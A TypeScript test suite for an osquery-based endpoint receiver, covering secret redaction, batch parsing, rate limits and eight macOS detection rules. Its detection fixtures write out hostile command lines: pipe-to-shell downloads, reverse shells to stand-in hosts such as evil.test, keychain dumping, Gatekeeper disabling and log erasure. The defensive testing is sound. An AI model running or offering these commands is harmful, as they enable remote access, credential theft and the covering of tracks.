import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { readFile } from 'node:fs/promises'
import { test } from 'node:test'
import { MAX_LOG_BYTES, PROCESS_QUERY_NAME, deviceKeyHash, enrolmentCodeHash, newDeviceKey, newEnrolmentCode, parseEnrolment, parseLogBatch, type ProcessRow } from '../server/endpoint/contract.js'
import { deviceRules, matchDeviceRules } from '../server/endpoint/detections.js'
import { getFindingGuidance } from '../server/finding-guidance.js'
import { TECHNIQUES } from '../src/features/workspace/overview/mitre.js'
import { redactCommandLine } from '../server/endpoint/redact.js'
import { createEndpointReceiver } from '../server/endpoint/receiver.js'
import type { EndpointAccess, EndpointReceiverStore } from '../server/endpoint/store.js'
import { endpointConfig } from '../server/endpoint/config.js'
import { createPrivateApi } from '../server/private-api.js'
import { endpointCondition } from '../server/endpoint/condition.js'
import type { DataStore, EndpointStore } from '../server/data-model.js'

const row = (columns: Record<string, unknown> = {}, extra: Record<string, unknown> = {}) => ({
  name: PROCESS_QUERY_NAME, action: 'added', unixTime: 1_790_000_000,
  columns: { pid: '42', parent: '1', path: '/bin/ls', cmdline: 'ls -la', username: 'synthetic', time: '1790000000', ...columns }, ...extra,
})
const enrolBody = (code: string) => ({
  enroll_secret: code, host_identifier: 'synthetic-uuid', platform_type: '21',
  host_details: { os_version: { name: 'macOS', version: '27.2' }, osquery_info: { version: '5.24.1' }, system_info: { computer_name: 'Synthetic Mac' } },
})
function fakeStore(access: EndpointAccess = { status: 'active', allowed: true, retryAfterSeconds: 1, workspaceKey: 'a' }) {
  const calls = { authorize: 0, ingest: [] as number[], enroll: 0, health: [] as string[] }
  const store: EndpointReceiverStore = {
    raiseFindings: async () => {},
    enroll: async () => { calls.enroll++; return true },
    authorize: async () => { calls.authorize++; return access },
    ingest: async (_hash, rows, dropped) => { calls.ingest.push(rows.length); return { accepted: rows.length, duplicates: 0, dropped } },
    reportHealth: async (_hash, reason) => { calls.health.push(reason) },
  }
  return { store, calls }
}
const post = (app: ReturnType<typeof createEndpointReceiver>, path: string, body: unknown, headers: Record<string, string> = {}) =>
  app.request(`/api/endpoint/v1/${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: typeof body === 'string' ? body : JSON.stringify(body) })
const log = (app: ReturnType<typeof createEndpointReceiver>, key: string, data: unknown[], headers: Record<string, string> = {}) =>
  post(app, 'log', { node_key: key, log_type: 'result', data }, { authorization: `NodeKey ${key}`, ...headers })

test('secrets on a command line are masked before storage', () => {
  const samples = [
    'tool --password=hunter2zz', 'tool --password hunter2zz', "tool --db-password 'hunter2zz x'", 'tool --api_key: hunter2zz', 'AWS_SECRET_ACCESS_KEY=hunter2zz aws s3 ls',
    'curl -u admin:hunter2zz https://example.test', 'curl https://admin:hunter2zz@example.test/', 'curl -H "Authorization: Bearer hunter2zz"', 'curl https://example.test/?token=hunter2zz',
    'mysql -uroot -phunter2zz', '/usr/bin/sshpass -p hunter2zz ssh example.test', 'openssl enc -pass pass:hunter2zz', 'cat secret --password hunter2zz', 'tool --password="hunter2zz',
    'curl -H Authorization: token hunter2zz https://example.test', 'curl -H "Authorization: Custom hunter2zz"', 'curl -H Authorization: ApiKey hunter2zz', 'tool --pass hunter2zz', 'DB_PASS=hunter2zz tool',
    'docker login -u synthetic -p hunter2zz', 'curl -H Cookie: a=1; session=hunter2zz', 'git clone https://hunter2zzhunter2zz@example.test/r', `tool ${'sk_' + 'live_'}hunter2zzhunter2zz`, `tool ${'glpat' + '-'}hunter2zzhunter2zzhunter`,
  ]
  for (const sample of samples) {
    const result = redactCommandLine(sample)
    assert.ok(!result.text.includes('hunter2zz'), result.text)
    assert.equal(result.redacted, true)
  }
  const shaped = `run ${'AKIA' + 'ABCDEFGHIJKLMNOP'} ${newDeviceKey()}`
  assert.equal(redactCommandLine(shaped).text, 'run [redacted] [redacted]')
  for (const plain of ['ls -la /tmp', 'cat secret notes.txt', 'ssh -p 22 example.test', 'mkdir -p /tmp/x', 'git clone ssh://git@example.test/r', 'compass --size 3', 'docker run -p 80:80 image']) assert.deepEqual(redactCommandLine(plain), { text: plain, redacted: false })
})

test('masking stays fast on hostile command lines', () => {
  const started = performance.now()
  for (const unit of ['-', 'password', '--password ', 'secret="', '://a:', 'token  ', '-u a', 'bearer ', "pwd='"]) redactCommandLine(unit.repeat(9000).slice(0, 8192))
  assert.ok(performance.now() - started < 500, 'nine worst-case lines must take well under half a second')
})

test('a full batch of hostile command lines cannot stall the receiver', () => {
  for (const unit of ['eyJ-', 'eyJaaaaaaaaaa-', 'authorization: x ', 'cookie: a=b;', 'cookie: a=b;a', '://aaaaaaaaaaaaaaaaaa', 'pass-', 'docker login -p']) {
    const line = unit.repeat(8192).slice(0, 8192)
    const started = performance.now()
    parseLogBatch({ node_key: 'x', log_type: 'result', data: Array.from({ length: 500 }, () => row({ cmdline: line })) })
    assert.ok(performance.now() - started < 1500, `${unit}: ${Math.round(performance.now() - started)} ms`)
  }
})

test('stalled senders cannot take every slot from other devices', async () => {
  const stalled = () => new ReadableStream({ start(controller) { controller.enqueue(new TextEncoder().encode('{')) } })
  const app = createEndpointReceiver({ ...fakeStore().store, authorize: async hash => ({ status: 'active', allowed: true, retryAfterSeconds: 1, workspaceKey: slowHashes.has(hash) ? 'slow' : 'other' }) })
  const slowHashes = new Set<string>()
  const open = (path: string, headers: Record<string, string>) => app.request(`/api/endpoint/v1/${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: stalled(), duplex: 'half' } as RequestInit)
  const pending: (Response | Promise<Response>)[] = []
  for (let index = 0; index < 4; index++) pending.push(open('enroll', {}))
  for (let index = 0; index < 4; index++) { const key = newDeviceKey(); slowHashes.add(deviceKeyHash(key)!); pending.push(open('log', { authorization: `NodeKey ${key}` })) }
  await new Promise(resolve => setTimeout(resolve, 50))
  assert.equal((await post(app, 'enroll', enrolBody(newEnrolmentCode()))).status, 503)
  const sameWorkspace = newDeviceKey(); slowHashes.add(deviceKeyHash(sameWorkspace)!)
  assert.equal((await log(app, sameWorkspace, [row()])).status, 503)
  assert.equal((await log(app, newDeviceKey(), [row()])).status, 200, 'another workspace is unaffected')
  for (const response of await Promise.all(pending)) assert.equal(response.status, 408)
})

test('bytes that are not valid text do not make a device resend its batch forever', async () => {
  const key = newDeviceKey(), { store, calls } = fakeStore()
  const text = JSON.stringify({ node_key: key, log_type: 'result', data: [row({ cmdline: 'tool ?' })] })
  const body = new TextEncoder().encode(text); body[text.indexOf('?')] = 0xff
  const response = await createEndpointReceiver(store).request('/api/endpoint/v1/log', { method: 'POST', headers: { 'content-type': 'application/json', authorization: `NodeKey ${key}` }, body })
  assert.equal(response.status, 200); assert.deepEqual(calls.ingest, [1])
})

test('process rows are normalised, deterministic, and unusable rows are counted', () => {
  const batch = parseLogBatch({ node_key: 'x', log_type: 'result', data: [
    row({ path: '/tmp/a\u202egnp.exe\u0000', cmdline: 'x\ud800y', env: 'SECRET=1' }), row({ pid: 'abc' }), row({ path: '' }), row({}, { name: 'other_query' }), row({}, { action: 'removed' }), 'junk',
  ] })
  assert.ok(batch.kind === 'result')
  assert.equal(batch.rows.length, 1); assert.equal(batch.dropped, 5)
  assert.equal(batch.rows[0].path, '/tmp/a\ufffdgnp.exe\ufffd'); assert.equal(batch.rows[0].command_line, 'x\ufffdy')
  assert.ok(!JSON.stringify(batch.rows).includes('SECRET'))
  const again = parseLogBatch({ log_type: 'result', data: [row(), row(), row({ pid: '43' })] })
  assert.ok(again.kind === 'result')
  assert.equal(again.rows[0].event_hash, again.rows[1].event_hash); assert.notEqual(again.rows[0].event_hash, again.rows[2].event_hash)
  const flood = parseLogBatch({ log_type: 'result', data: Array(1500).fill(row()) })
  assert.ok(flood.kind === 'result'); assert.equal(flood.rows.length, 1024); assert.equal(flood.dropped, 476)
})

test('enrolment details are parsed and bounded', () => {
  const code = newEnrolmentCode()
  assert.deepEqual(parseEnrolment(enrolBody(code)), { codeHash: enrolmentCodeHash(code), hostName: 'Synthetic Mac', platform: 'macos', osVersion: 'macOS 27.2', agentVersion: '5.24.1' })
  assert.equal(parseEnrolment(enrolBody('guess')).codeHash, null)
  assert.throws(() => parseEnrolment({ ...enrolBody(code), platform_type: '4' }))
})

test('every refusal carries an error member, so osquery keeps its logs, and never tells it to drop its key', async () => {
  const key = newDeviceKey(), other = newDeviceKey()
  const active = createEndpointReceiver(fakeStore().store)
  const withAccess = (access: EndpointAccess) => createEndpointReceiver(fakeStore(access).store)
  const broken = createEndpointReceiver({ ...fakeStore().store, authorize: async () => { throw new Error('database detail') } })
  const revokedMidway = createEndpointReceiver({ ...fakeStore().store, ingest: async () => null })
  const cases: [number, Response][] = [
    [401, await post(active, 'log', { node_key: key, log_type: 'result', data: [] })],
    [401, await post(active, 'log', { node_key: other, log_type: 'result', data: [] }, { authorization: `NodeKey ${key}` })],
    [401, await log(withAccess(null), key, [row()])],
    [403, await log(withAccess({ status: 'pending', allowed: true, retryAfterSeconds: 1, workspaceKey: 'a' }), key, [row()])],
    [403, await log(withAccess({ status: 'revoked', allowed: true, retryAfterSeconds: 1, workspaceKey: 'a' }), key, [row()])],
    [403, await log(revokedMidway, key, [row()])],
    [429, await log(withAccess({ status: 'active', allowed: false, retryAfterSeconds: 9, workspaceKey: 'a' }), key, [row()])],
    [503, await log(broken, key, [row()])],
    [400, await post(active, 'log', '{bad', { authorization: `NodeKey ${key}` })],
    [400, await post(active, 'log', { node_key: key, log_type: 'other', data: [] }, { authorization: `NodeKey ${key}` })],
    [400, await log(active, key, [], { origin: 'https://example.test' })],
    [413, await log(active, key, [], { 'content-encoding': 'gzip' })],
    [413, await post(active, 'log', ' '.repeat(MAX_LOG_BYTES + 1), { authorization: `NodeKey ${key}` })],
    [401, await post(active, 'enroll', enrolBody('guess'))],
    [401, await post(createEndpointReceiver({ ...fakeStore().store, enroll: async () => false }), 'enroll', enrolBody(newEnrolmentCode()))],
    [404, await post(active, 'config', {})],
    [405, await active.request('/api/endpoint/v1/log')],
    [404, await active.request('/api/workspace/v1/events')],
  ]
  for (const [status, response] of cases) {
    const text = await response.text()
    const body = JSON.parse(text) as Record<string, unknown>
    assert.equal(response.status, status, text)
    assert.ok(typeof body.error === 'string' && body.error.length > 0, text)
    assert.ok(!('node_invalid' in body)); assert.ok(!text.includes('database detail'))
  }
})

test('an accepted batch replies with an empty object and stores only valid rows', async () => {
  const { store, calls } = fakeStore()
  const app = createEndpointReceiver(store)
  const key = newDeviceKey()
  const response = await log(app, key, [row(), row({ pid: 'bad' })])
  assert.equal(response.status, 200); assert.deepEqual(await response.json(), {}); assert.deepEqual(calls.ingest, [1])
  const status = await post(app, 'log', { node_key: key, log_type: 'status', data: [{}] }, { authorization: `NodeKey ${key}` })
  assert.deepEqual(await status.json(), {}); assert.equal(calls.ingest.length, 1)
})

test('only a known reason is taken from device diagnostics, and hostile diagnostics are harmless', async () => {
  const { store, calls } = fakeStore(); const app = createEndpointReceiver(store); const key = newDeviceKey()
  const missing = 'Event publisher not enabled: endpointsecurity: EndpointSecurity client lacks user TCC permissions'
  const status = (data: unknown[]) => post(app, 'log', { node_key: key, log_type: 'status', data }, { authorization: `NodeKey ${key}` })
  for (const data of [[], [null, 1, 'x', []], [{ message: 5 }], [{ message: 'Executing scheduled query veycord_processes' }], [{ note: missing }], [{ message: 'x'.repeat(5000) + missing }]]) assert.equal((await status(data)).status, 200)
  assert.deepEqual(calls.health, [])
  assert.equal((await status([{ message: 'other' }, { message: missing }])).status, 200)
  assert.deepEqual(calls.health, ['full_disk_access'])
  const wrongKey = await post(app, 'log', { node_key: newDeviceKey(), log_type: 'status', data: [{ message: missing }] }, { authorization: `NodeKey ${key}` })
  assert.equal(wrongKey.status, 401); assert.equal(calls.health.length, 1)
})

test('a device is never called healthy without a recent record', () => {
  const now = Date.parse('2026-12-23T12:00:00Z'), ago = (minutes: number) => new Date(now - minutes * 60_000).toISOString()
  const device = { status: 'active' as const, approvedAt: ago(600), lastSeenAt: ago(0), lastRecordAt: ago(1), lastStartedAt: ago(1), healthReason: null, healthReportedAt: null }
  const blocked = { ...device, healthReason: 'full_disk_access' as const, healthReportedAt: ago(5) }
  const cases: [string, Parameters<typeof endpointCondition>[0], string, string | null][] = [
    ['records now', device, 'reporting', null], ['waiting', { ...device, status: 'pending' }, 'waiting', null], ['revoked', { ...blocked, status: 'revoked' }, 'revoked', null],
    ['connected, records stopped', { ...device, lastRecordAt: ago(90) }, 'no_records', null], ['connected, never a record', { ...device, lastRecordAt: null }, 'no_records', null],
    ['just approved', { ...device, approvedAt: ago(2), lastRecordAt: null }, 'starting', null], ['asleep', { ...device, lastSeenAt: ago(120), lastRecordAt: ago(120) }, 'quiet', null],
    ['approved, then never heard from', { ...device, lastSeenAt: null, lastRecordAt: null }, 'quiet', null],
    ['approved after it was switched off', { ...device, approvedAt: ago(30), lastSeenAt: ago(3000), lastRecordAt: null }, 'quiet', null],
    ['blocked, still sending old records', { ...blocked, lastRecordAt: ago(1), lastStartedAt: ago(6) }, 'no_records', 'full_disk_access'],
    ['blocked', { ...blocked, lastRecordAt: null, lastStartedAt: null }, 'no_records', 'full_disk_access'], ['blocked after working', { ...blocked, lastRecordAt: ago(6), lastStartedAt: ago(6) }, 'no_records', 'full_disk_access'],
    ['limit reached within one batch', { ...device, healthReason: 'daily_limit', healthReportedAt: ago(1) }, 'no_records', 'daily_limit'],
    ['fixed', { ...blocked, lastRecordAt: ago(4), lastStartedAt: ago(4) }, 'reporting', null], ['blocked, then asleep', { ...blocked, lastSeenAt: ago(120), lastRecordAt: null }, 'quiet', null],
  ]
  for (const [name, facts, condition, cause] of cases) assert.deepEqual(endpointCondition(facts, now), { condition, cause }, name)
})

test('unknown keys are remembered, networks are limited, and one device sends one batch at a time', async () => {
  const unknown = fakeStore(null)
  const app = createEndpointReceiver(unknown.store, { clientNetworks: () => ['203.0.113.9'] })
  const key = newDeviceKey()
  await log(app, key, []); await log(app, key, [])
  assert.equal(unknown.calls.authorize, 1, 'a rejected key does not reach the database twice')
  for (let index = 0; index < 19; index++) await log(app, newDeviceKey(), [])
  assert.equal((await log(app, newDeviceKey(), [])).status, 429)

  const enrolling = fakeStore()
  const enrolApp = createEndpointReceiver(enrolling.store, { clientNetworks: () => ['203.0.113.9'] })
  for (let index = 0; index < 5; index++) assert.equal((await post(enrolApp, 'enroll', enrolBody(newEnrolmentCode()))).status, 200)
  assert.equal((await post(enrolApp, 'enroll', enrolBody(newEnrolmentCode()))).status, 429); assert.equal(enrolling.calls.enroll, 5)

  let release = () => {}
  const slow = fakeStore()
  const slowApp = createEndpointReceiver({ ...slow.store, ingest: async () => { await new Promise<void>(resolve => { release = resolve }); return { accepted: 0, duplicates: 0, dropped: 0 } } })
  const first = log(slowApp, key, [row()])
  await new Promise(resolve => setTimeout(resolve, 20))
  assert.equal((await log(slowApp, key, [row()])).status, 429)
  release(); assert.equal((await first).status, 200)
})

test('the receiver refuses to start with any secret that could read application data', () => {
  const env = { SENTINEL_ENDPOINT_DATABASE_URL: 'postgresql://sentinel_endpoint@127.0.0.1/veycord' }
  assert.equal(endpointConfig(env).port, 8788)
  for (const name of ['DATABASE_URL', 'SENTINEL_API_TOKEN', 'SENTINEL_AUTH_SECRET', 'SENTINEL_AUTH_DATABASE_URL', 'DATABASE_ADMIN_URL', 'SENTINEL_BACKUP_KEY', 'SENTINEL_ENDPOINT_DB_PASSWORD']) assert.throws(() => endpointConfig({ ...env, [name]: 'x' }))
  assert.throws(() => endpointConfig({ ...env, SENTINEL_ENDPOINT_HOST: '0.0.0.0' }))
  assert.throws(() => endpointConfig({ ...env, SENTINEL_ENDPOINT_HOST: '0.0.0.0', SENTINEL_ENDPOINT_ALLOW_NETWORK_BIND: 'true' }), /TLS/)
  assert.throws(() => endpointConfig({ ...env, SENTINEL_ENDPOINT_HOST: '0.0.0.0', SENTINEL_ENDPOINT_ALLOW_NETWORK_BIND: 'true', SENTINEL_TLS_CERT_FILE: 'a', SENTINEL_TLS_KEY_FILE: 'b', SENTINEL_TRUSTED_IP_HEADER: 'cf-connecting-ip' }))
})

test('the shipped device configuration cannot be steered by the server and never collects environment variables', async () => {
  const flags = await readFile(new URL('../infra/endpoint/osquery.macos.flags', import.meta.url), 'utf8')
  for (const flag of ['--config_plugin=filesystem', '--disable_distributed=true', '--disable_carver=true', '--disable_reenrollment=true', '--disable_extensions=true']) assert.ok(flags.includes(flag), flag)
  const config = JSON.parse(await readFile(new URL('../infra/endpoint/osquery.macos.conf', import.meta.url), 'utf8')) as { schedule: Record<string, { query: string }> }
  assert.deepEqual(Object.keys(config.schedule), [PROCESS_QUERY_NAME])
  assert.doesNotMatch(config.schedule[PROCESS_QUERY_NAME].query, /\benv\b|\*/)
})

test('changing devices needs a fresh administrator check, and revoking works while collection is off', async () => {
  const id = '11111111-1111-4111-8111-111111111111'
  let fresh = false
  const changes: string[] = []
  const endpoints: EndpointStore = {
    listEndpoints: async () => [], listEndpointProcesses: async () => ({ data: [], nextCursor: null }),
    issueEndpointEnrolment: async () => ({ expiresAt: '2026-12-23T00:00:00.000Z' }),
    approveEndpoint: async () => { changes.push('approve'); return true }, revokeEndpoint: async () => { changes.push('revoke'); return true },
  }
  const build = (enabled: boolean) => createPrivateApi({ store: {} as DataStore, token: 'a'.repeat(48), prefix: '/api/workspace/v1', authenticate: async (_c, next) => { await next() }, manageCollector: async () => fresh, endpoints: { store: endpoints, enabled } })
  const send = (app: ReturnType<typeof build>, path: string, method = 'POST') => app.request(`http://localhost/api/workspace/v1/endpoints${path}`, { method })
  const on = build(true)
  for (const path of ['/enrolments', `/${id}/approve`, `/${id}/revoke`]) assert.equal((await send(on, path)).status, 403)
  assert.deepEqual(changes, [])
  fresh = true
  const issued = await send(on, '/enrolments'); assert.equal(issued.status, 201)
  assert.match((await issued.json() as { data: { code: string } }).data.code, /^vse_[\w-]{43}$/)
  const off = build(false)
  assert.equal((await send(off, '/enrolments')).status, 503); assert.equal((await send(off, `/${id}/revoke`)).status, 200)
  assert.equal((await send(on, `/${id}/processes?limit=10`, 'GET')).status, 200)
  assert.equal((await send(on, `/${id}/processes?limit=1000`, 'GET')).status, 400)
  assert.equal((await send(on, `/${id}/processes?cursor=abc`, 'GET')).status, 400, 'a cursor needs its exact range')
  assert.equal((await send(on, '?limit=1', 'GET')).status, 400)
  assert.equal((await send(on, `/${id}/delete`)).status, 404)
  assert.equal((await send(on, `/${id}/revoke`, 'GET')).status, 405)
})

const started = (path: string, command_line = path): ProcessRow => ({ event_hash: createHash('sha256').update(path + command_line).digest('hex'), started_at: new Date().toISOString(), pid: 10, parent_pid: 1, path, command_line, redacted: false, user_name: 'synthetic', signing_id: null, code_directory_hash: null })
const suspicious: Record<string, ProcessRow[]> = {
  'VC-DEV-001': [started('/bin/sh', 'sh -c curl -fsSL https://example.test/a | bash'), started('/bin/zsh', 'zsh -c wget -qO- example.test | sudo /bin/sh'), started('/bin/bash', 'bash -c echo aGk= | base64 -D | sh'),
    ...['curl a.test | sh; rm a', 'curl a.test | bash&', 'curl a.test | sh\ufffdls', 'curl a.test | gunzip | sh', 'curl a.test | /usr/bin/env bash', 'bash <(curl a.test)', 'bash -c "$(curl a.test)"', 'eval "$(wget -qO- a.test)"'].map(text => started('/bin/sh', `sh -c ${text}`))],
  'VC-DEV-002': [started('/bin/bash', 'bash -c bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'), started('/opt/homebrew/bin/ncat', 'ncat 192.0.2.1 4444 -e /bin/sh'), started('/usr/bin/nc', 'nc -e sh 192.0.2.1 4444'), started('/bin/bash', 'bash -c exec 5<>/dev/tcp/evil.test/443; cat <&5')],
  'VC-DEV-003': [started('/usr/bin/osascript', 'osascript -e display dialog "Enter your password" default answer "" with hidden answer')],
  'VC-DEV-004': [started('/usr/bin/security', 'security dump-keychain -d'), started('/bin/cp', 'cp /Users/synthetic/Library/Keychains/login.keychain-db /tmp/k'), started('/usr/bin/zip', 'zip -r k.zip /Users/synthetic/Library/Keychains')],
  'VC-DEV-005': [started('/usr/sbin/spctl', 'spctl --master-disable'), started('/usr/sbin/spctl', 'spctl --global-disable')],
  'VC-DEV-006': [started('/usr/bin/xattr', 'xattr -d com.apple.quarantine /Applications/Tool.app'), started('/usr/bin/xattr', 'xattr -cr /tmp/Tool.app')],
  'VC-DEV-007': [started('/usr/bin/log', 'log erase --all'), started('/bin/rm', 'rm -rf /private/var/log/system.log'), started('/bin/rm', 'rm -rf /var/log/*'), started('/bin/rm', 'rm -rf /var/log')],
  'VC-DEV-008': [started('/bin/launchctl', 'launchctl load -w /tmp/com.example.plist'), started('/bin/launchctl', 'launchctl bootstrap gui/501 /Users/Shared/x.plist')],
}
const ordinary = [
  ...['curl a.test || sh fallback.sh', 'V=$(curl -s a.test/version)', 'curl a.test | sh-report', 'echo > /dev/tcp/localhost/5432', 'echo > /dev/tcp/db.test/5432', 'bash -i >& /dev/tcp/127.0.0.1/80 0>&1'].map(text => started('/bin/sh', `sh -c ${text}`)),
  started('/usr/bin/nc', 'nc -c example.sh 80'), started('/usr/bin/nc', 'nc -c a.test 25'), started('/bin/rm', 'rm -f /var/log/myapp-install.log'),
  started('/bin/zsh', 'zsh -c curl -o file.zip https://example.test/file.zip'), started('/bin/sh', 'sh -c cat notes.txt | sort'), started('/usr/bin/curl', 'curl https://example.test | bash'),
  started('/bin/bash', 'bash -c curl https://example.test/status | shasum'), started('/usr/bin/nc', 'nc -z example.test 443'), started('/usr/bin/osascript', 'osascript -e display dialog "Hello"'),
  started('/usr/bin/security', 'security find-certificate -a'), started('/bin/ls', 'ls /Users/synthetic/Library/Keychains/login.keychain-db'), started('/usr/sbin/spctl', 'spctl --status'),
  started('/usr/bin/xattr', 'xattr -l file'), started('/usr/bin/log', 'log show --last 1h'), started('/bin/rm', 'rm -rf /tmp/build'), started('/bin/launchctl', 'launchctl list'),
  started('/bin/launchctl', 'launchctl load /Library/LaunchAgents/com.example.plist'), started('/usr/bin/grep', 'grep -r dump-keychain /dev/tcp/1/2 docs'),
]

test('device rules match what they describe and leave ordinary programs alone', () => {
  assert.deepEqual(deviceRules.map(rule => rule.id).sort(), Object.keys(suspicious).sort())
  for (const [id, rows] of Object.entries(suspicious)) for (const row of rows) assert.deepEqual(matchDeviceRules([row]), [{ event_hash: row.event_hash, rule_id: id }], row.command_line)
  for (const row of ordinary) assert.deepEqual(matchDeviceRules([row]), [], row.command_line)
  for (const rule of deviceRules) { assert.ok(getFindingGuidance(rule.id), rule.id); assert.ok(TECHNIQUES[rule.techniqueId], rule.techniqueId) }
})

test('the rules for devices are listed only where devices are switched on', async () => {
  const ids = async (enabled: boolean) => {
    const api = createPrivateApi({ store: {} as DataStore, token: 'a'.repeat(48), prefix: '/api/workspace/v1', authenticate: async (_c, next) => { await next() }, endpoints: { store: {} as never, enabled } })
    const response = await api.request('/api/workspace/v1/rules')
    assert.equal(response.status, 200)
    return ((await response.json()).data as { id: string }[]).map(item => item.id)
  }
  assert.equal((await ids(false)).filter(id => id.startsWith('VC-DEV-')).length, 0)
  assert.equal((await ids(true)).filter(id => id.startsWith('VC-DEV-')).length, 8)
})

test('a flood of one warning sign cannot push out another program or rule, and the result fits the database limit', () => {
  const flood = ['xattr', 'cp'].flatMap(program => Array.from({ length: 400 }, (_, index) => started(`/tmp/${index}/${program}`, program === 'cp' ? `cp login.keychain-db ${index}` : `xattr -c ${index}`)))
  const found = matchDeviceRules([...flood, suspicious['VC-DEV-004'][0], suspicious['VC-DEV-007'][0]])
  assert.deepEqual(['VC-DEV-004', 'VC-DEV-006', 'VC-DEV-007'].map(id => found.filter(item => item.rule_id === id).length), [7, 6, 1])
  const programs = ['sh', 'bash', 'zsh', 'dash', 'ksh', 'nc', 'ncat', 'netcat', 'osascript', 'security', 'cp', 'cat', 'tar', 'zip', 'ditto', 'rsync', 'scp', 'mv', 'spctl', 'xattr', 'log', 'rm', 'launchctl']
  const everything = ' x hidden answer dump-keychain login.keychain --global-disable -c erase /var/log load /tmp/x curl a | sh -e sh -i /dev/tcp/192.0.2.1/1'
  const most = matchDeviceRules(programs.flatMap(program => Array.from({ length: 44 }, (_, index) => started(`/${index}/${program}`, everything))))
  assert.ok(most.length > 100 && most.length <= 200, `${most.length}`)
})

test('old records cannot hide a current one', () => {
  const at = (days: number, name: string) => ({ ...started('/bin/sh', `sh -c curl a.test/${name} | sh`), started_at: new Date(Date.now() - days * 86_400_000).toISOString() })
  const today = at(0, 'today')
  assert.equal(matchDeviceRules([...Array.from({ length: 8 }, (_, index) => at(3, `old-${index}`)), today])[0].event_hash, today.event_hash)
  assert.deepEqual(matchDeviceRules([...Array.from({ length: 8 }, (_, index) => at(8, `refused-${index}`)), today]).map(item => item.event_hash), [today.event_hash])
})

test('a full batch of hostile text cannot stall the rules', () => {
  const texts = ['curl ', 'curl | ', '|', '| sudo ', '| /a/', 'sh $(', 'sh -c ', '/dev/tcp/', '/dev/tcp/a/1 ', 'x', ' ', ' -e ', '-eeee', '/var/log/', '/tmp/', ' /tmp', 'eval ', 'login.keychai', '0>']
  for (const text of texts) for (const program of ['sh', 'ncat', 'rm', 'cp', 'launchctl', 'xattr']) {
    const rows = Array.from({ length: 1024 }, () => started(`/bin/${program}`, text.repeat(Math.floor(4096 / text.length))))
    const before = performance.now()
    matchDeviceRules(rows)
    const took = performance.now() - before
    assert.ok(took < 400, `${took} ms for ${program} with ${JSON.stringify(text)}`)
  }
})

test('matches are raised after the records are stored, and a failure makes the device send again', async () => {
  const calls: string[] = []; let broken = false
  const key = newDeviceKey()
  const store: EndpointReceiverStore = {
    enroll: async () => true, reportHealth: async () => {}, authorize: async () => ({ status: 'active', allowed: true, retryAfterSeconds: 1, workspaceKey: 'w' }),
    ingest: async (_key, rows) => { calls.push(`stored ${rows.length}`); return { accepted: rows.length, duplicates: 0, dropped: 0 } },
    raiseFindings: async (_key, _workspace, matches) => { if (broken) throw new Error('down'); calls.push(`raised ${matches.map(item => item.rule_id)}`) },
  }
  const app = createEndpointReceiver(store)
  const send = async (cmdline: string) => {
    const response = await app.request('/api/endpoint/v1/log', { method: 'POST', headers: { 'content-type': 'application/json', authorization: `NodeKey ${key}` }, body: JSON.stringify({ node_key: key, log_type: 'result', data: [{ name: PROCESS_QUERY_NAME, action: 'added', unixTime: Math.floor(Date.now() / 1000), columns: { pid: '1', parent: '1', path: '/usr/bin/security', cmdline, time: String(Math.floor(Date.now() / 1000))} }] }) })
    return [response.status, 'error' in (await response.json() as object)]
  }
  assert.deepEqual(await send('security list-keychains'), [200, false]); assert.deepEqual(calls, ['stored 1'])
  assert.deepEqual(await send('security dump-keychain'), [200, false]); assert.deepEqual(calls, ['stored 1', 'stored 1', 'raised VC-DEV-004'])
  broken = true
  assert.deepEqual(await send('security dump-keychain'), [503, true])
})
